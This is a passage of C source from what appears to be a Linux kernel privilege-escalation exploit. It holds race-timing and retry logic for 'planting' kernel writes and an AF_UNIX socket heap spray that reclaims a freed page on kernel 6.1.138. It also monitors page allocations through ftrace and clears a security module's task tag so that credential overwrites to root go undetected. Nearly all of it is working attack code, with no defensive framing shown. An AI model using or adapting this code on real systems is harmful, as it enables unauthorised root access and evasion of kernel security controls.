                             atomic_load(&g_stage_page->t_leader_gone),
                             atomic_load(&g_stage_page->t_h2_end),
                             atomic_load(&g_stage_page->t_kill),
                             g_order_wait_b_ns);
}

static void log_timing_miss(int tag, const struct timer_timing *t)
{
    logf("[verify] plant%d timing-miss hold-short hold_us=%llu lever_us=%llu "
         "margin_us=%lld exit_files=%d\n",
         tag, t->hold_ns / 1000ull, t->lever_ns / 1000ull,
         t->margin_ns / 1000, g_exit_files);
}

static void log_timing_unreturned(int tag, const struct timer_timing *t)
{
    logf("[verify] plant%d timing-miss hold-unreturned lever_us=%llu "
         "exit_files=%d\n",
         tag, t->lever_ns / 1000ull, g_exit_files);
}

static void log_timing_terminal(const struct timer_timing *t)
{
    if (g_timing_terminal_logged)
        return;
    g_timing_terminal_logged = 1;
    if (t->hold_unreturned)
    {
        logf("[!] timing: hold-unreturned at zombie (second hold not "
             "returned; lever_us=%llu exit_files=%d)\n",
             t->lever_ns / 1000ull, g_exit_files);
        return;
    }
    if (g_exit_fixed)
        logf("[!] timing: hold-short, exit_files fixed at %d "
             "(hold_us=%llu lever_us=%llu)\n",
             g_exit_files, t->hold_ns / 1000ull, t->lever_ns / 1000ull);
    else
        logf("[!] timing: hold-short, retune exhausted "
             "(hold_us=%llu lever_us=%llu exit_files=%d)\n",
             t->hold_ns / 1000ull, t->lever_ns / 1000ull, g_exit_files);
}

/* A timing-rejected plant: the readback probe (if a reap could have written)
 * wins as ground truth; otherwise retune the exit lever in auto mode.
 * Returns 1 = accept as landed, 0 = retry. */
static int timing_after_reject(const struct plant_res *r,
                               stage_probe_fn probe, void *ctx)
{
    if (r->timing.hold_unreturned)
        return 0;
    if (r->reaped && probe && probe(ctx) == 1)
    {
        logf("[verify] plant readback=landed (timing predictor contradicted; "
             "readback wins; exit_files=%d)\n", g_exit_files);
        return 1;
    }
    if (TRIGGER == TRIGGER_KILLABLE && !g_exit_fixed &&
        g_retune_count < (int)TIMER_RETUNE_MAX)
    {
        int nf = timer_lever_retune(g_exit_files, r->timing.hold_ns,
                                    r->timing.lever_ns, g_order_wait_b_ns);

        if (nf != g_exit_files)
        {
            logf("[verify] retune exit_files %d->%d (hold_us=%llu lever_us=%llu "
                 "margin_us=%lld)\n", g_exit_files, nf,
                 r->timing.hold_ns / 1000ull, r->timing.lever_ns / 1000ull,
                 r->timing.margin_ns / 1000);
            g_exit_files = nf;
            g_retune_count++;
        }
    }
    return 0;
}

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out,
                       stage_probe_fn probe, void *probe_ctx)
{
    struct plant_res r;
    struct timer_timing last = {0};
    int last_miss = 0;

    for (int attempt = 1; attempt <= g_stage_attempts; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : (mode == 3 ? "ptr" : "zero"), attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
        if (r.timing_miss)
        {
            last = r.timing;
            last_miss = 1;
            /* hold-unreturned has no measured hold and no retunable lever:
             * fail closed at once (terminal line below, then park). */
            if (r.timing.hold_unreturned)
                break;
            if (timing_after_reject(&r, probe, probe_ctx))
            {
                if (out)
                    *out = r;
                return 0;
            }
        }
        else
        {
            /* The final failing plant was not a timing miss. */
            last_miss = 0;
        }
        {
            /* A hold-short miss says nothing about the arm: keep it. */
            int next = (TRIGGER == TRIGGER_KILLABLE && g_order &&
                        !r.timing_miss)
                           ? timer_arm_next(g_arm_mode, r.outcome, r.d_phase)
                           : g_arm_mode;

            logf("[+] arm: outcome=%s dphase=%s kill=%s arm=%s -> %s\n",
                 timer_outcome_name(r.outcome),
                 timer_d_phase_name(r.d_phase),
                 timer_kill_reason_name(r.kill_reason), timer_arm_name(r.arm),
                 timer_arm_name(next));
            if (next != g_arm_mode)
                g_arm_mode = next;
        }
    }
    if (last_miss)
        log_timing_terminal(&last);
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

/* --- vr.ko per-task tag clear (shared policy, src/core/vrko) -----------------
 * The module's cred hook evaluates only an untagged task, so the victim must
 * be untagged before any credential write: without this the plant lands and
 * the child dies at its next syscall return with euid or fsuid 0 (measured
 * E1, qemu-timer/excerpts). Both endgames clear here, through the plant.
 * The shared policy writes ONLY the flags word (tag A + the syscall-tracepoint
 * bit); tag B is deliberately left untouched because its aligned window is
 * thread_info.cpu on 6.x and thread_info.scs_sp on 5.10. */
static int vrko_stage_write_zero(void *ctx, unsigned long long addr, const char *what)
{
    return stage_write(addr, 0, what, (unsigned char *)ctx, NULL, NULL,
                       NULL) == 0 ? 0 : -1;
}

static int vrko_clear_child(unsigned char *raw, const char *release)
{
    struct vrko_probe probe;
    struct vrko_decision dec;
    struct vrko_targets targets;
    int st;

    memset(&probe, 0, sizeof(probe));
    vrko_probe_modules(&probe);
    dec = vrko_decide(g_vrko_mode, vrko_major_from_release(release), &probe);
    logf("[+] vr.ko tag clear: mode=%s recommended=%d effective=%d kernel_major=%d probe=%d reason=%s\n",
         vrko_mode_name(g_vrko_mode), dec.recommended, dec.clear, dec.major,
         probe.present, dec.reason);
    if (!dec.clear)
        return 0;
    if (g_vrko_mode == VRKO_MODE_ON && !dec.recommended)
        logf("[!] vr.ko tag clear: the user choice forces the writes (recommended=0)\n");
    if (!g_child_task) {
        logf("[-] vr.ko tag clear: child task not leaked\n");
        return -1;
    }
    vrko_plan(g_child_task, &targets);
    st = vrko_clear(&targets, vrko_stage_write_zero, raw);
    if (st == VRKO_CLEAR_OK) {
        logf("[+] vr.ko tags cleared (task=%#llx)\n", g_child_task);
        return 0;
    }
    logf("[-] vr.ko tag clear failed\n");
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
/* TAXONOMY BUILD: env-overridable volumes (TIMER_SPRAY_PRE/POST); 0/0 is the
 * forced B-free state.  TIMER_SPRAY_EARLY=1 selects the R3b.2 schedule: one
 * continuous stream released before the target execs, instead of the
 * after-zombie phase 1 and the free-event-released phase 2. */
static int g_spray_pre = SPRAY_PRE, g_spray_post = SPRAY_POST;
static int g_spray_early;
/* R3b.3 diagnostic: the old tool polled its wait_zombie loop on the victim
 * CPU every 1 ms, a periodic preemption of the exec thread; this reproduces
 * it for the landing-rate A/B (off by default). */
static int g_log_on_victim;
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void ensure_pool(void)
{
    int snd = 16 << 20;

    if (g_pool_n)
        return;
    for (int i = 0; i < SPRAY_SOCKS; i++)
    {
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
            break;
        setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
        setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
        g_pool_n++;
    }
    if (!g_pool_n)
        park_forever("no spray sockets");
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * V3B BUILD.  What one 8192-byte spray write allocates on 6.1.138:
 * unix_stream_sendmsg computes data_len=8192, header_len=0, and
 * alloc_skb_with_frags(0, 8192, max_page_order=3) takes its order-1 arm --
 * one alloc_pages(order 1) per write, gfp =
 * (GFP_KERNEL & ~__GFP_DIRECT_RECLAIM) | __GFP_COMP | __GFP_NOWARN
 * (net/unix/af_unix.c, net/core/skbuff.c).  The same thread can also allocate
 * an order-1 slab page for skbuff_head_cache (32 x 256 B per 2-page slab,
 * about one write in 32); SLUB always sets __GFP_NORETRY on a slab page, the
 * frag path never does, and a slab page does NOT carry the payload.  Only the
 * frag-signature hit may be reaped; every other touch parks.
 *
 * mm_page_alloc gfp bits on this kernel (events/kmem/mm_page_alloc/format):
 * __GFP_DIRECT_RECLAIM 0x400, __GFP_NOWARN 0x2000, __GFP_NORETRY 0x10000.
 */
#define GFP_NORETRY 0x10000ULL

struct tax_state
{
    int hit;                 /* frag-signature order-1 alloc at slab_pfn */
    int hit_pid;
    unsigned long long hit_gfp;
    int slab_pid;            /* spray-tid order-1 slab page (no payload) */
    unsigned long long slab_gfp;
    int foreign_pid;         /* non-spray order-1 alloc at slab_pfn */
    unsigned long long foreign_gfp;
    int split_pid;           /* order-0 alloc touching one half */
    unsigned long long split_pfn;
    unsigned long long split_gfp;
    int split_half;
    int block_pid;           /* order >= 2 alloc covering the pair */
    unsigned block_order;
    unsigned long long block_pfn;
};

static struct tax_state g_tax;

static int is_spray_tid(int pid)
{
    for (int j = 0; j < SPRAY_THREADS; j++)
        if (pid == atomic_load(&g_spray_tids[j]))
            return 1;
    return 0;
}

/*
 * Classify every mm_page_alloc record whose block intersects the victim's
 * 8 KiB slab pair [slab_pfn, slab_pfn+2).  Sticky across polls; returns the
 * frag-signature hit.  The frame layout is the one the rest of the file uses:
 * [i-8] type, [i-4] pid, [i] pfn, [i+8] order, [i+16] gfp_flags.
 */
static int scan_page_alloc_ev(const unsigned char *b, size_t n,
                              unsigned long long slab_pfn)
{
    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long pfn, gfp;
        unsigned order;
        int pid;
        size_t gfp_at;

        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pfn = u64(b, i);
        order = u32(b, i + 8);
        if (order > 10)
            continue;
        if (!(pfn < slab_pfn + 2 && pfn + (1ULL << order) > slab_pfn))
            continue;
        gfp_at = i - 8 + g_page_gfp_off;
        if (gfp_at + g_page_gfp_size > n)
            continue;
        gfp = g_page_gfp_size == 4 ? (unsigned long long)u32(b, gfp_at)
                                   : u64(b, gfp_at);
        pid = (int)u32(b, i - 4);
        if (order == 1 && pfn == slab_pfn)
        {
            if (is_spray_tid(pid) && !(gfp & GFP_NORETRY))
            {
                if (!g_tax.hit)
                {
                    g_tax.hit = 1;
                    g_tax.hit_pid = pid;
                    g_tax.hit_gfp = gfp;
                }
            }
            else if (is_spray_tid(pid))
            {
                if (!g_tax.slab_pid)
                {
                    g_tax.slab_pid = pid;
                    g_tax.slab_gfp = gfp;
                }
            }
            else if (!g_tax.foreign_pid)
            {
                g_tax.foreign_pid = pid;
                g_tax.foreign_gfp = gfp;
            }
        }
        else if (order == 0)
        {
            if (!g_tax.split_pid)
            {
                g_tax.split_pid = pid;
                g_tax.split_pfn = pfn;
                g_tax.split_gfp = gfp;
                g_tax.split_half = (int)(pfn - slab_pfn);
            }
        }
        else if (!g_tax.block_pid)
        {
            g_tax.block_pid = pid;
            g_tax.block_order = order;
            g_tax.block_pfn = pfn;
        }
    }
    return g_tax.hit;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin_role(a->cpu, "spray");
    /* TIMER_SPRAY_IDLE=1: sleep in the pre-burst wait.  A sched_yield loop
     * leaves a runnable spray thread on the victim CPU through the trigger,
     * competing with the exec thread and the crasher at the microsecond the
     * crasher must win; the R3 standalone test (no spray threads) lands
     * 8/10.  The wake latency here is 100us, far inside the free window. */
    while (!atomic_load(&g_burst))
    {
        if (g_spray_idle)
            usleep(100);
        else
            sched_yield();
    }
    if (g_spray_early)
    {
        /* R3b.2: one stream from the release through the free window.  The
         * free event is observed for the record, never acted on -- a reader
         * cannot react inside the allocator's window. */
        while (!atomic_load(&g_stop_spray) &&
               w < g_spray_pre + g_spray_post)
        {
            int k = a->sock_first + (w % a->sock_count);

            (void)write(g_pool[k][0], a->payload, SOCKBUF);
            w++;
        }
        return NULL;
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < g_spray_pre)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
    {
        if (g_spray_idle)
            usleep(100);
        else
            sched_yield();
    }
    while (!atomic_load(&g_stop_spray) && w < g_spray_pre + g_spray_post)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

/* Internal tuning: not the profile schema and not user-facing.  The compiled
 * defaults below are overridden by an optional private JSON document
 * (--tuning) and finally by the diagnostic TIMER_* environment. */
struct timer_tuning
{
    int gate; /* -1 auto (trigger), 0/1 explicit */
    unsigned gate_vmas;
    unsigned gate_spin;
    unsigned crash_wait;
    unsigned stage_attempts;
    unsigned long vma_count;
    int spray_pre;
    int spray_post;
    int spray_early;
    int log_on_victim;
    int spray_idle;  /* -1 auto */
    int leader_away; /* -1 auto */
    int kill_dump;   /* -1 auto */
};
static struct timer_tuning g_tuning =
{
    .gate = -1,
    .gate_vmas = GATE_VMAS_DEFAULT,
    .gate_spin = 50000,
    .crash_wait = 50000000,
    .stage_attempts = 8,
    .vma_count = VMA_COUNT_DEFAULT,
    .spray_pre = SPRAY_PRE,
    .spray_post = SPRAY_POST,
    .spray_early = 0,
    .log_on_victim = 0,
    .spray_idle = -1,
    .leader_away = -1,
    .kill_dump = -1,
};
/* Set only when the tuning document supplies gate.vmas; otherwise the
 * compiled per-trigger default applies. */
static int g_tuning_gate_vmas_set;

static int tune_u64(const struct gl_json_value *obj, const char *key,
                    unsigned long long *out)
{
    const struct gl_json_value *v = obj ? gl_json_get(obj, key) : NULL;

    if (!v || v->type == GL_JSON_NULL)
        return -1;
    return gl_json_u64(v, out);
}

static int tune_bool(const struct gl_json_value *obj, const char *key, int *out)
{
    const struct gl_json_value *v = obj ? gl_json_get(obj, key) : NULL;

    if (!v || v->type != GL_JSON_BOOL)
        return -1;
    return gl_json_bool(v, out);
}

static void tuning_apply(void)
{
    if (g_tuning.gate >= 0)
        g_gate_env = (g_tuning.gate != 0);
    g_gate_vmas = g_tuning_gate_vmas_set
                      ? g_tuning.gate_vmas
                      : (TRIGGER == TRIGGER_KILLABLE ? KILLABLE_GATE_VMAS
                                                    : GATE_VMAS_DEFAULT);
    g_gate_spin = g_tuning.gate_spin;
    g_crash_wait = g_tuning.crash_wait;
    g_stage_attempts = (int)g_tuning.stage_attempts;
    g_vma_count = g_tuning.vma_count;
    g_spray_pre = g_tuning.spray_pre;
    g_spray_post = g_tuning.spray_post;
    g_spray_early = g_tuning.spray_early;
    g_log_on_victim = g_tuning.log_on_victim;
    if (g_tuning.spray_idle >= 0)
        g_spray_idle = g_tuning.spray_idle;
    if (g_tuning.leader_away >= 0)
        g_leader_away = g_tuning.leader_away;
    if (g_tuning.kill_dump >= 0)
        g_kill_dump = g_tuning.kill_dump;
}

static int tuning_load(const char *path)
{
    FILE *f;
    char *buf;
    size_t len = 0;
    struct gl_json_document doc;
    char err[256];
    const struct gl_json_value *root, *o;
    unsigned long long v;
    int b;

    if (!path || !*path)
        return 0;
    f = fopen(path, "rb");
    if (!f)
    {
        logf("[-] tuning: cannot open %s (using defaults)\n", path);
        return -1;
    }
    buf = malloc(64u << 10);
    if (!buf)
    {
        fclose(f);
        return -1;
    }
    while (len < (64u << 10))
    {
        size_t n = fread(buf + len, 1, (64u << 10) - len, f);

        if (!n)
            break;
        len += n;
    }
    fclose(f);
    if (gl_json_parse(buf, len, &doc, err, sizeof(err)))
    {
        logf("[-] tuning: %s (using defaults)\n", err);
        free(buf);
        return -1;
    }
    root = &doc.root;
    if ((o = gl_json_get(root, "gate")) && o->type == GL_JSON_OBJECT)
    {
        if (!tune_bool(o, "enabled", &b))
            g_tuning.gate = b;
        if (!tune_u64(o, "vmas", &v) && v >= 256 && v <= 60000)
        {
            g_tuning.gate_vmas = (unsigned)v;
            g_tuning_gate_vmas_set = 1;
        }
        if (!tune_u64(o, "spin", &v) && v <= 100000000ull)
            g_tuning.gate_spin = (unsigned)v;
        if (!tune_u64(o, "crash_wait", &v))
            g_tuning.crash_wait = (unsigned)v;
    }
    if ((o = gl_json_get(root, "spray")) && o->type == GL_JSON_OBJECT)
    {
        if (!tune_u64(o, "pre", &v) && v <= 1000000ull)
            g_tuning.spray_pre = (int)v;
        if (!tune_u64(o, "post", &v) && v <= 1000000ull)
            g_tuning.spray_post = (int)v;
        if (!tune_bool(o, "early", &b))
            g_tuning.spray_early = b;
        if (!tune_bool(o, "idle", &b))
            g_tuning.spray_idle = b;
        if (!tune_bool(o, "log_on_victim", &b))
            g_tuning.log_on_victim = b;
    }
    if (!tune_u64(root, "stage_attempts", &v) && v >= 1 && v <= 64)
        g_tuning.stage_attempts = (unsigned)v;
    if (!tune_u64(root, "vma_count", &v) && v >= 256 && v <= 60000)
        g_tuning.vma_count = (unsigned long)v;
    if (!tune_bool(root, "leader_away", &b))
        g_tuning.leader_away = b;
    if (!tune_bool(root, "kill_dump", &b))
        g_tuning.kill_dump = b;
    gl_json_free(&doc);
    free(buf);
    logf("[+] tuning %s: gate=%d vmas=%u spin=%u crash_wait=%u attempts=%u "
         "vma_count=%lu\n",
         path, g_tuning.gate, g_tuning.gate_vmas, g_tuning.gate_spin,
         g_tuning.crash_wait, g_tuning.stage_attempts, g_tuning.vma_count);
    return 0;
}

static void plant_env_init(void)
{
    const char *e;

    /* Compiled trigger defaults, then the internal tuning document (loaded
     * once at startup by tuning_load), then the diagnostic environment.  The
     * gate is on for both triggers: on core_state it is the rendezvous, on
     * killable it is the ordered release's first hold. */
    g_gate_env = (TRIGGER == TRIGGER_CORE_STATE) ||
                 (TRIGGER == TRIGGER_KILLABLE);
    /* The exit-work lever is resolved once per run (first plant): env
     * TIMER_EXIT_FILES > compiled per-trigger default; an explicit env value
     * is fixed, the default is auto and may be retuned down in-run by the
     * timing verifier.  Later plants keep the current (possibly retuned)
     * value. */
    if (!g_exit_files_inited)
    {
        g_exit_files = (TRIGGER == TRIGGER_KILLABLE) ? KILLABLE_EXIT_FILES
                                                     : EXIT_FILES_DEFAULT;
        g_exit_fixed = 0;
        if ((e = getenv("TIMER_EXIT_FILES")))
        {
            int v = atoi(e);

            if (v >= 0 && v <= EXIT_FILES_MAX)
            {
                g_exit_files = v;
                g_exit_fixed = 1;
            }
        }
        g_exit_files_inited = 1;
        if (g_exit_fixed)
            logf("[+] exit lever: manual %d (fixed)\n", g_exit_files);
        else
            logf("[+] exit lever: auto seed=%d (retunable)\n", g_exit_files);
    }
    g_spray_idle = (TRIGGER == TRIGGER_CORE_STATE);
    g_leader_away = (TRIGGER == TRIGGER_CORE_STATE);
    g_kill_dump = (TRIGGER == TRIGGER_CORE_STATE);
    tuning_apply();

    /* TAXONOMY BUILD: 0/0 forces the B-free state (page frees, no spray can
     * take it), which is what the reap-cost test needs. */
    if ((e = getenv("TIMER_SPRAY_PRE")))
        g_spray_pre = atoi(e);
    if ((e = getenv("TIMER_SPRAY_POST")))
        g_spray_post = atoi(e);
    if ((e = getenv("TIMER_SPRAY_EARLY")))
        g_spray_early = atoi(e);
    if ((e = getenv("TIMER_LOG_ON_VICTIM")))
        g_log_on_victim = atoi(e);
    /* The mmap-lock gate is the default for both triggers (on killable it is
     * the ordered release's first hold); the env is only an opt-out
     * (TIMER_GATE=0, A/B and diagnostics). */
    if ((e = getenv("TIMER_GATE")))
        g_gate_env = atoi(e) != 0;
    if ((e = getenv("TIMER_GATE_SPIN")))
        g_gate_spin = strtoul(e, NULL, 10);
    if ((e = getenv("TIMER_GATE_WAIT")))
        g_crash_wait = strtoul(e, NULL, 10);
    if ((e = getenv("TIMER_GATE_VMAS")))
    {
        unsigned long v = strtoul(e, NULL, 10);

        if (v >= 256 && v <= 60000)
            g_gate_vmas = (unsigned)v;
    }
    if ((e = getenv("TIMER_SPRAY_IDLE")))
        g_spray_idle = atoi(e);
    if ((e = getenv("TIMER_LEADER_AWAY")))
        g_leader_away = atoi(e);
    if ((e = getenv("TIMER_KILL_DUMP")))
        g_kill_dump = atoi(e);
    if ((e = getenv("TIMER_STAGE_ATTEMPTS")))
        g_stage_attempts = atoi(e);
    if ((e = getenv("TIMER_VMA_COUNT")))
    {
        unsigned long v = strtoul(e, NULL, 10);

        if (v >= 256 && v <= 60000)
            g_vma_count = v;
    }
    /* The ordered-release constants are internal and bounded (the plan's B;
     * TIMER_EXIT_FILES was resolved once with the lever above); these
     * overrides exist for the device series and the checker, not as
     * user-facing knobs. */
    if ((e = getenv("TIMER_ORDER_B_US")))
    {
        unsigned long long v = strtoull(e, NULL, 10) * 1000ull;

        if (v <= ORDER_B_MAX_NS)
            g_order_wait_b_ns = v;
    }
    if ((e = getenv("TIMER_ORDER")))
        g_order_env = atoi(e) != 0;
    /* The killable gate exists only for the ordered release: TIMER_ORDER=0
     * is the old-shape control (no gate; the lockers alone). */
    if (TRIGGER == TRIGGER_KILLABLE)
    {
        g_gate_env = g_gate_env && g_order_env;
        /* The ordered path needs the victim for the exec thread: the leader
         * (and, in the old shape, the lockers' contention) otherwise shares
         * it, and a 40 ms scheduling gap after the arm can outrun the first
         * hold (measured 2026-12-12: t4 131 ms vs h1 108 ms, the leader never
         * seen blocked).  The away option pins the leader to a locker CPU,
         * as the core_state ordered release does. */
        if (g_gate_env)
            g_leader_away = 1;
    }
    /* The ordered release's arm event.  TIMER_ARM=d|h1 is diagnostic-only
     * (never app-set); the default is h1, and timer_arm_next() retries d
     * only when an h1 plant failed on the arm side while a pre-exchange 'D'
     * was actually observed (docs/analysis/timer-h1-arm-plan.md). */
    if (!g_arm_env_loaded)
    {
        const char *a = getenv("TIMER_ARM");

        if (a != NULL && timer_arm_parse(a, &g_arm_mode) != 0)
        {
            logf("[!] arm: unknown TIMER_ARM='%s' (d|h1); using d\n", a);
            g_arm_mode = TIMER_ARM_D;
        }
        logf("[+] arm: %s\n", timer_arm_name(g_arm_mode));
        g_arm_env_loaded = 1;
    }
    g_obs_no_d = getenv("TIMER_OBS_NO_D") != NULL;
    g_obs_post = getenv("TIMER_OBS_POST") != NULL;
    /* h1 needs the killable trigger and the ordered gate.  The core_state
     * crash is an mm writer whose release stays on the D arm. */
    if (g_arm_mode == TIMER_ARM_H1 &&
        (TRIGGER != TRIGGER_KILLABLE || !g_order_env || !g_gate_env))
    {
        logf("[!] arm: h1 needs killable + the ordered gate; using d\n");
        g_arm_mode = TIMER_ARM_D;
    }
    if (g_stage_attempts < 1)
        g_stage_attempts = 1;
}

/* Log the stage page relative to the gate-in stamp (absolute us when no gate
 * ran).  The relative unit is microseconds. */
static void log_obs_hist(int tag, const char *when);

static void log_plant_stage(int tag, const char *when)
{
    unsigned long long t1, t2, t3, t4, t5, cf, cx, tk, now;
    unsigned long long th1, th2a, th2q, th2e, tld, trun, tlgo, ted, h2h;
    long long r2, r3, r4, r5, rcf, rcx, rk, kd, kz;
    long long rh1, rh2a, rh2q, rh2e, rld, rrun, rlgo, red;
    int krc, kerr;
    unsigned mv;

    if (!g_stage_page)
        return;
    t1 = atomic_load(&g_stage_page->t[1]);
    t2 = atomic_load(&g_stage_page->t[2]);
    t3 = atomic_load(&g_stage_page->t[3]);
    t4 = atomic_load(&g_stage_page->t[4]);
    t5 = atomic_load(&g_stage_page->t[5]);
    cf = atomic_load(&g_stage_page->t_crash_flag);
    cx = atomic_load(&g_stage_page->t_crash_fault);
    tk = atomic_load(&g_stage_page->t_kill);
    th1 = atomic_load(&g_stage_page->t_h1_end);
    th2a = atomic_load(&g_stage_page->t_h2_arm);
    th2q = atomic_load(&g_stage_page->t_h2_queued);
    th2e = atomic_load(&g_stage_page->t_h2_end);
    tld = atomic_load(&g_stage_page->t_leader_d);
    trun = atomic_load(&g_stage_page->t_leader_run);
    tlgo = atomic_load(&g_stage_page->t_leader_gone);
    ted = atomic_load(&g_stage_page->t_exec_d);
    h2h = atomic_load(&g_stage_page->h2_hold_us);
    krc = atomic_load(&g_stage_page->kill_ret);
    kerr = atomic_load(&g_stage_page->kill_errno);
    now = now_ns();
    if (t1)
    {
        r2 = (long long)(t2 - t1) / 1000;
        r3 = (long long)(t3 - t1) / 1000;
        r4 = (long long)(t4 - t1) / 1000;
        r5 = (long long)(t5 - t1) / 1000;
        rcf = (long long)(cf - t1) / 1000;
        rcx = (long long)(cx - t1) / 1000;
        rk = tk ? (long long)(tk - t1) / 1000 : -1;
        rh1 = th1 ? (long long)(th1 - t1) / 1000 : -1;
        rh2a = th2a ? (long long)(th2a - t1) / 1000 : -1;
        rh2q = th2q ? (long long)(th2q - t1) / 1000 : -1;
        rh2e = th2e ? (long long)(th2e - t1) / 1000 : -1;
        rld = tld ? (long long)(tld - t1) / 1000 : -1;
        rrun = trun ? (long long)(trun - t1) / 1000 : -1;
        rlgo = tlgo ? (long long)(tlgo - t1) / 1000 : -1;
        red = ted ? (long long)(ted - t1) / 1000 : -1;
        if (!t2) r2 = -1;
        if (!t3) r3 = -1;
        if (!t4) r4 = -1;
        if (!t5) r5 = -1;
        if (!cf) rcf = -1;
        if (!cx) rcx = -1;
    }
    else
    {
        r2 = t2 ? (long long)(t2 / 1000) : -1;
        r3 = t3 ? (long long)(t3 / 1000) : -1;
        r4 = t4 ? (long long)(t4 / 1000) : -1;
        r5 = t5 ? (long long)(t5 / 1000) : -1;
        rcf = cf ? (long long)(cf / 1000) : -1;
        rcx = cx ? (long long)(cx / 1000) : -1;
        rk = tk ? (long long)(tk / 1000) : -1;
        rh1 = th1 ? (long long)(th1 / 1000) : -1;
        rh2a = th2a ? (long long)(th2a / 1000) : -1;
        rh2q = th2q ? (long long)(th2q / 1000) : -1;
        rh2e = th2e ? (long long)(th2e / 1000) : -1;
        rld = tld ? (long long)(tld / 1000) : -1;
        rrun = trun ? (long long)(trun / 1000) : -1;
        rlgo = tlgo ? (long long)(tlgo / 1000) : -1;
        red = ted ? (long long)(ted / 1000) : -1;
    }
    /* kd: the killer's latency after the exec entered execve (us).
     * kz: the parent's observation time minus the kill (us): kill->zombie at
     * the zombie log, kill->reap at the reap log. */
    kd = (t4 && tk) ? (long long)(tk - t4) / 1000 : -1;
    kz = tk ? (long long)(now - tk) / 1000 : -1;
    if (!tk)
    {
        krc = -1;
        kerr = -1;
    }
    else if (krc >= 0)
        kerr = 0;
    /* The post-plant ordering invariants (timer-core-state-d-hardening-plan
     * §13): pure comparison of the recorded stamps; mv = 0 on a plant that
     * followed the scheduled order. */
    mv = timer_order_violations(
        g_arm_mode, atomic_load(&g_stage_page->d_phase), tld, th1, th2a,
        th2q, cf, tlgo, th2e, g_order_wait_b_ns);
    /* Ordered release (core_state, gate on): h1/h2a/h2e/h2h are the two holds
     * (h2a is the second hold's request), d/run/gone the parent's observations
     * of the old main thread (run is where the crash is released), serr the
     * fail-closed code.  A zero h2e is expected on a working plant: the
     * crash's zap kills the gate at the second hold's return. */
    logf("[stage] plant%d %s stage=%u err=%u timeout=%u hold=%lluus vmas=%u "
         "t1=%lld t2=%lld t3=%lld t4=%lld t5=%lld "
         "cf=%lld cx=%lld kill=%lld kd=%lld kz=%lld krc=%d kerr=%d "
         "h1=%lld h2a=%lld h2q=%lld h2e=%lld h2h=%llu d=%lld run=%lld gone=%lld "
         "ed=%lld serr=%u ord=%d files=%d un=%d us(%s) arm=%s dph=%s krsn=%s wq=%s mv=%u\n",
         tag, when, atomic_load(&g_stage_page->stage),
         atomic_load(&g_stage_page->err), atomic_load(&g_stage_page->timeout),
         atomic_load(&g_stage_page->gate_hold_us),
         atomic_load(&g_stage_page->gate_vmas),
         (long long)(t1 ? 0 : -1), r2, r3, r4, r5, rcf, rcx, rk, kd, kz,
         krc, kerr, rh1, rh2a, rh2q, rh2e, h2h, rld, rrun, rlgo, red,
         atomic_load(&g_stage_page->sched_err), g_order,
         atomic_load(&g_stage_page->prep_nfiles),
         atomic_load(&g_stage_page->prep_unshared),
         t1 ? "rel" : "abs", timer_arm_name(g_arm_mode),
         timer_d_phase_name(atomic_load(&g_stage_page->d_phase)),
         timer_kill_reason_name(atomic_load(&g_stage_page->kill_reason)),
         atomic_load(&g_stage_page->h2_queued_wchan_ok)
             ? g_stage_page->h2_queued_wchan
             : "-",
         mv);
    if (mv && strcmp(when, "zombie") == 0)
        logf("[!] order model-failed plant%d: mviol=%#x (arm=%s dph=%s "
             "h1=%lld h2a=%lld h2q=%lld cf=%lld gone=%lld h2e=%lld)\n",
             tag, mv, timer_arm_name(g_arm_mode),
             timer_d_phase_name(atomic_load(&g_stage_page->d_phase)),
             rh1, rh2a, rh2q, rcf, rlgo, rh2e);
    /*
     * The killable lockers' coverage at the kill.  L<i> is slot i's last
     * hold: in/out (us, relative to t1) and the hold count; held=1 means the
     * hold spanned t_kill; gap is t_kill - out when the last hold ended
     * before the kill.  tg is the old tid's vanish and kg = t_kill - tg is
     * the killer's own dispatch; t4 -> tg is the exec's window under the
     * lockers.  The parent reads after the reap, so an in-flight hold shows
     * as in > out.
     */
    {
        char hb[256];
        int off = 0;
